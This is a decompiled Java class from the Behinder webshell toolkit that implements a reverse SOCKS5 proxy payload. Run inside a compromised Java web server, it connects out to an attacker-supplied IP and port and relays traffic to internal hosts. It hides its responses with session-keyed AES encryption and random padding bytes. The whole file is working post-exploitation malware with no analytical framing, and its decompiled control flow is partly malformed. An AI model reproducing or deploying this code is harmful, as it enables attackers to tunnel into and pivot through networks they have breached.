/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.lang.reflect.Method;
import java.net.InetAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.channels.SocketChannel;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class RemoteSocksProxy
implements Runnable {
    public static String action;
    public static String remoteIP;
    public static String remotePort;
    private Object Request;
    private Object Response;
    private Object Session;
    private int listenPort = 5555;
    private String threadType;
    private Long threadID;
    private Map<String, Object> paramMap;

    public RemoteSocksProxy(String threadType, Map<String, Object> paramMap) {
        this.threadType = threadType;
        this.paramMap = paramMap;
    }

    public RemoteSocksProxy(String threadType, Map<String, Object> paramMap, Long threadID) {
        this.threadType = threadType;
        this.paramMap = paramMap;
        this.threadID = threadID;
    }

    public RemoteSocksProxy() {
    }

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Loose catch block
     */
    public boolean equals(Object obj) {
        block25: {
            HashMap<String, String> result;
            block24: {
                try {
                    this.fillContext(obj);
                } catch (Exception e) {
                    return true;
                }
                result = new HashMap<String, String>();
                HashMap<String, Object> paramMap = new HashMap<String, Object>();
                paramMap.put("remoteIP", remoteIP);
                paramMap.put("remotePort", remotePort);
                paramMap.put("request", this.Request);
                paramMap.put("response", this.Response);
                paramMap.put("session", this.Session);
                if (action.equals("create")) {
                    try {
                        new Thread(new RemoteSocksProxy("link", paramMap)).start();
                        result.put("status", "success");
                        result.put("msg", "success");
                    } catch (Exception e) {
                        result.put("status", "fail");
                        result.put("msg", e.getMessage());
                    }
                    break block24;
                }
                if (!action.equals("stop")) break block24;
                Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
                while (keys2.hasMoreElements()) {
                    String key = keys2.nextElement().toString();
                    if (!key.startsWith("socks_")) continue;
                    Object socket = this.sessionGetAttribute(this.Session, key);
                    this.sessionRemoveAttribute(this.Session, key);
                    if (socket.getClass().getName().indexOf("SocketChannel") >= 0) {
                        try {
                            ((SocketChannel)socket).close();
                        } catch (IOException e) {}
                        continue;
                    }
                    if (socket.getClass().getName().indexOf("ServerSocket") >= 0) {
                        try {
                            ((ServerSocket)socket).close();
                        } catch (IOException e) {}
                        continue;
                    }
                    try {
                        ((Socket)socket).close();
                    } catch (IOException e) {}
                }
                result.put("status", "success");
                result.put("msg", "success");
            }
            try {
                Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                Method write = so.getClass().getMethod("write", byte[].class);
                write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            } catch (Exception e) {
                e.printStackTrace();
            }
            break block25;
            catch (Exception e) {
                try {
                    result.put("status", "fail");
                    result.put("msg", e.getMessage());
                } catch (Throwable throwable) {
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                    } catch (Exception e2) {
                        e2.printStackTrace();
                    }
                    throw throwable;
                }
                try {
                    Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                    Method write = so.getClass().getMethod("write", byte[].class);
                    write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                    so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                    so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                } catch (Exception e3) {
                    e3.printStackTrace();
                }
            }
        }
        return true;
    }

    @Override
    public void run() {
        if (this.threadType.equals("link")) {
            HashMap<String, Object> paramMap = new HashMap<String, Object>();
            try {
                long threadID = Thread.currentThread().getId();
                Object session = this.paramMap.get("session");
                paramMap.put("session", session);
                Socket outerSocket = new Socket(remoteIP, Integer.parseInt(remotePort));
                String outerSocketHash = "socks_outer_" + outerSocket.getLocalPort() + "_" + remoteIP + "_" + remotePort;
                this.sessionSetAttribute(session, outerSocketHash, outerSocket);
                paramMap.put("outerSocketHash", outerSocketHash);
                new Thread(new RemoteSocksProxy("session", paramMap)).start();
            } catch (IOException e) {
                e.printStackTrace();
            }
        } else if (this.threadType.equals("session")) {
            Object session = this.paramMap.get("session");
            Socket outerSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("outerSocketHash").toString());
            try {
                if (this.handleSocks(outerSocket)) {
                    Thread writer = new Thread(new RemoteSocksProxy("sessionWrite", this.paramMap));
                    writer.start();
                    Thread reader = new Thread(new RemoteSocksProxy("sessionRead", this.paramMap));
                    reader.start();
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        } else if (this.threadType.equals("sessionRead")) {
            Object session = this.paramMap.get("session");
            Socket outerSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("outerSocketHash").toString());
            Socket targetSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("targetSocketHash").toString());
            if (outerSocket != null) {
                try {
                    byte[] buf = new byte[512];
                    int bytesRead = targetSocket.getInputStream().read(buf);
                    while (bytesRead > 0) {
                        outerSocket.getOutputStream().write(buf, 0, bytesRead);
                        outerSocket.getOutputStream().flush();
                        bytesRead = targetSocket.getInputStream().read(buf);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                try {
                    outerSocket.close();
                    targetSocket.close();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        } else if (this.threadType.equals("sessionWrite")) {
            Object session = this.paramMap.get("session");
            Socket outerSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("outerSocketHash").toString());
            Socket targetSocket = (Socket)this.sessionGetAttribute(session, this.paramMap.get("targetSocketHash").toString());
            if (outerSocket != null) {
                try {
                    byte[] buf = new byte[512];
                    int bytesRead = outerSocket.getInputStream().read(buf);
                    while (bytesRead > 0) {
                        targetSocket.getOutputStream().write(buf, 0, bytesRead);
                        targetSocket.getOutputStream().flush();
                        bytesRead = outerSocket.getInputStream().read(buf);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
                try {
                    outerSocket.close();
                    targetSocket.close();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
        }
    }

    private boolean handleSocks(Socket socket) throws Exception {
        int ver = socket.getInputStream().read();
        new Thread(new RemoteSocksProxy("link", this.paramMap)).start();
        if (ver == 5) {
            return this.parseSocks5(socket);
        }
        if (ver == 4) {
            return this.parseSocks4(socket);
        }
        return false;
    }

    private boolean parseSocks5(Socket socket) throws Exception {
        int atyp;
        int rsv;
        int cmd;
        DataInputStream ins = new DataInputStream(socket.getInputStream());
        DataOutputStream os = new DataOutputStream(socket.getOutputStream());
        int nmethods = ins.read();
        for (int i = 0; i < nmethods; ++i) {
            int n = ins.read();
        }
        os.write(new byte[]{5, 0});
        int version2 = ins.read();
        if (version2 == 2) {
            version2 = ins.read();
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        } else {
            cmd = ins.read();
            rsv = ins.read();
            atyp = ins.read();
        }
        byte[] targetPort = new byte[2];
        String host = "";
        if (atyp == 1) {
            byte[] target = new byte[4];
            ins.readFully(target);
            ins.readFully(targetPort);
            String[] tempArray = new String[4];
            for (int i = 0; i < target.length; ++i) {
                int temp = target[i] & 0xFF;
                tempArray[i] = temp + "";
            }
            for (String temp : tempArray) {
                host = host + temp + ".";
            }
            host = host.substring(0, host.length() - 1);
        } else if (atyp == 3) {
            int targetLen = ins.read();
            byte[] target = new byte[targetLen];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        } else if (atyp == 4) {
            byte[] target = new byte[16];
            ins.readFully(target);
            ins.readFully(targetPort);
            host = new String(target);
        }
        int port = (targetPort[0] & 0xFF) * 256 + (targetPort[1] & 0xFF);
        if (cmd == 2 || cmd == 3) {
            throw new Exception("not implemented");
        }
        if (cmd == 1) {
            host = InetAddress.getByName(host).getHostAddress();
            try {
                Socket targetSocket = new Socket(host, port);
                String targetSocketHash = "socks_target_" + targetSocket.getLocalPort() + "_" + host + "_" + port;
                this.paramMap.put("targetSocketHash", targetSocketHash);
                this.sessionSetAttribute(this.paramMap.get("session"), targetSocketHash, targetSocket);
                os.write(RemoteSocksProxy.mergeByteArray({5, 0, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
                return true;
            } catch (Exception e) {
                os.write(RemoteSocksProxy.mergeByteArray({5, 5, 0, 1}, InetAddress.getByName(host).getAddress(), targetPort));
                throw new Exception(String.format("[%s:%d] Remote failed", host, port));
            }
        }
        throw new Exception("Socks5 - Unknown CMD");
    }

    private boolean parseSocks4(Socket socket) {
        return false;
    }

    public static byte[] mergeByteArray(byte[] ... byteArray) {
        int totalLength = 0;
        for (int i = 0; i < byteArray.length; ++i) {
            if (byteArray[i] == null) continue;
            totalLength += byteArray[i].length;
        }
        byte[] result = new byte[totalLength];
        int cur = 0;
        for (int i = 0; i < byteArray.length; ++i) {
            if (byteArray[i] == null) continue;
            System.arraycopy(byteArray[i], 0, result, cur, byteArray[i].length);
            cur += byteArray[i].length;
        }
        return result;
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private static String base64encode(String content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content.getBytes("UTF-8")});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content.getBytes("UTF-8")});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                value = RemoteSocksProxy.base64encode(value);
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

